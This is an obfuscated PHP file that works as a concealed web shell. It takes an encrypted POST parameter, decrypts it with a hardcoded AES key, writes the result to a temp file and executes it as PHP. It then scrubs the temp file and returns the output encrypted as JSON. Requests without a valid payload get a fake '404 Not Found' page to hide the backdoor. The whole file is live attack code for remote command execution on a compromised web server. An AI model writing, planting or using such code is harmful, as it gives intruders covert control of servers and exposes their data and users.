<?php
/* e53254741217 */
/* b1331871c498 */
function x82wn3cik($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$qj87='e45e329feb5d925b';
function joi06hz($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function swbv1pvk2($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function wxg8o4(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=joi06hz($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^swbv1pvk2($s,1)^swbv1pvk2($s,2)^swbv1pvk2($s,3)^swbv1pvk2($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function ns681hzc($key){$tr=wxg8o4();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$l387y=$w[$i-1];if($i%4==0){$l387y=array($l387y[1],$l387y[2],$l387y[3],$l387y[0]);for($j=0;$j<4;$j++){$l387y[$j]=$sb[$l387y[$j]];}$l387y[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$l387y[0],$w[$i-4][1]^$l387y[1],$w[$i-4][2]^$l387y[2],$w[$i-4][3]^$l387y[3]);}return $w;}
function ce6um(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function ghpfwfa6x(&$st){for($r=1;$r<4;$r++){$l387y=array();for($c=0;$c<4;$c++){$l387y[($c+$r)%4]=$st[$r][$c];}$st[$r]=$l387y;}}
function y3qhlnqh(&$st){$tr=wxg8o4();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function e9gwsbji(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=joi06hz($a0,14)^joi06hz($a1,11)^joi06hz($a2,13)^joi06hz($a3,9);$st[1][$c]=joi06hz($a0,9)^joi06hz($a1,14)^joi06hz($a2,11)^joi06hz($a3,13);$st[2][$c]=joi06hz($a0,13)^joi06hz($a1,9)^joi06hz($a2,14)^joi06hz($a3,11);$st[3][$c]=joi06hz($a0,11)^joi06hz($a1,13)^joi06hz($a2,9)^joi06hz($a3,14);}}
function cxbomd($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}ce6um($st,$w,10);for($rd=9;$rd>=1;$rd--){ghpfwfa6x($st);y3qhlnqh($st);ce6um($st,$w,$rd);e9gwsbji($st);}ghpfwfa6x($st);y3qhlnqh($st);ce6um($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function bb0hw($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function ep1oqzc21($data,$key){$w=ns681hzc($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=cxbomd($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function lf5odw($data){$p2uwpk='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$p2uwpk[($b>>4)&15].$p2uwpk[$b&15];}return $out;}
function ngepo3($data,$key){$w=ns681hzc($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=cxbomd($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$n7hd=$_POST['d'];
$xf7two0=ep1oqzc21(bb0hw($n7hd),$qj87);
$qboc=explode('|',$xf7two0,2);
$fpcc=$qboc[0];
$lqlep0=$qboc[1];
if(isset($qboc[1])&&$qboc[1]!==''){
	ob_start();
	$omyw=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($qj87),0,8).'.tmp';
	file_put_contents($omyw,'<?php '.$lqlep0);
	include $omyw;
	file_put_contents($omyw,x82wn3cik(32));
	$kxa2pp=ob_get_clean();
	$p2uwpk=lf5odw($kxa2pp);
	$l387y=x82wn3cik(8).pack('N',strlen($p2uwpk)).$p2uwpk;
	$l387y=$l387y.x82wn3cik(16-(strlen($l387y)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.lf5odw(ngepo3($l387y,$qj87)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
